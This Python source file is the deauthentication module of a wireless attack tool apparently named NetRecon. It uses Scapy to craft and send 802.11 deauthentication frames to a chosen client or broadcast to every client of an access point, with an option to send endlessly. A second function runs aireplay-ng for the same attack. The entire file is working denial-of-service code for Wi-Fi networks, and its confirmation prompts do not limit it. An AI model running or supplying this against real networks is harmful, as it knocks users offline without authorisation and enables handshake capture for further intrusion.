"""
NetRecon — Deauthentication Module
Craft and send deauth frames using Scapy for targeted and broadcast deauth.
"""

import time
from netrecon.utils.console import (
    console, print_success, print_error, print_info, print_warning, confirm_action
)


def send_deauth(
    interface: str,
    ap_mac: str,
    target_mac: str = "ff:ff:ff:ff:ff:ff",
    count: int = 10,
    interval: float = 0.1,
    reason: int = 7,
) -> int:
    """Send deauthentication frames to a specific client or broadcast.

    Args:
        interface: Monitor mode interface
        ap_mac: Access Point BSSID
        target_mac: Target client MAC (broadcast = all clients)
        count: Number of deauth frames to send (0 = infinite)
        interval: Delay between frames in seconds
        reason: Deauth reason code

    Returns:
        Number of frames sent
    """
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp

    is_broadcast = target_mac.lower() == "ff:ff:ff:ff:ff:ff"
    target_desc = "ALL CLIENTS (broadcast)" if is_broadcast else target_mac

    print_info(f"Target AP:     {ap_mac}")
    print_info(f"Target Client: {target_desc}")
    print_info(f"Frame Count:   {'Infinite (Ctrl+C to stop)' if count == 0 else count}")

    if not confirm_action(f"Send deauth frames to {target_desc} on AP {ap_mac}?"):
        print_warning("Cancelled by user.")
        return 0

    # Craft deauth frames in both directions
    dot11 = Dot11(addr1=target_mac, addr2=ap_mac, addr3=ap_mac)
    frame1 = RadioTap() / dot11 / Dot11Deauth(reason=reason)

    dot11_rev = Dot11(addr1=ap_mac, addr2=target_mac, addr3=ap_mac)
    frame2 = RadioTap() / dot11_rev / Dot11Deauth(reason=reason)

    sent = 0
    try:
        if count == 0:
            console.print("[warning]  Sending continuously... Ctrl+C to stop[/warning]")
            while True:
                sendp(frame1, iface=interface, verbose=False)
                sendp(frame2, iface=interface, verbose=False)
                sent += 2
                if sent % 20 == 0:
                    console.print(f"[muted]  Sent {sent} frames...[/muted]", end="\r")
                time.sleep(interval)
        else:
            from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("{task.completed}/{task.total}"),
                console=console,
            ) as progress:
                task = progress.add_task("[red]Sending deauth...", total=count)
                for _ in range(count):
                    sendp(frame1, iface=interface, verbose=False)
                    sendp(frame2, iface=interface, verbose=False)
                    sent += 2
                    progress.update(task, advance=1)
                    time.sleep(interval)
    except KeyboardInterrupt:
        print_warning("\nStopped by user.")

    print_success(f"Sent {sent} deauth frames total")
    return sent


def send_deauth_aireplay(
    interface: str, ap_mac: str, target_mac: str | None = None, count: int = 10,
) -> bool:
    """Send deauth using aireplay-ng (alternative method)."""
    import subprocess

    cmd = ["aireplay-ng", "--deauth", str(count), "-a", ap_mac]
    if target_mac:
        cmd.extend(["-c", target_mac])
    cmd.append(interface)

    print_info(f"Running: {' '.join(cmd)}")
    if not confirm_action("Execute aireplay-ng deauth attack?"):
        return False

    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=count * 2 + 30)
        console.print(f"[muted]{result.stdout}[/muted]")
        if result.returncode == 0:
            print_success("Deauth attack completed")
            return True
        else:
            print_error(f"aireplay-ng error: {result.stderr}")
            return False
    except subprocess.TimeoutExpired:
        print_warning("aireplay-ng timed out")
        return False
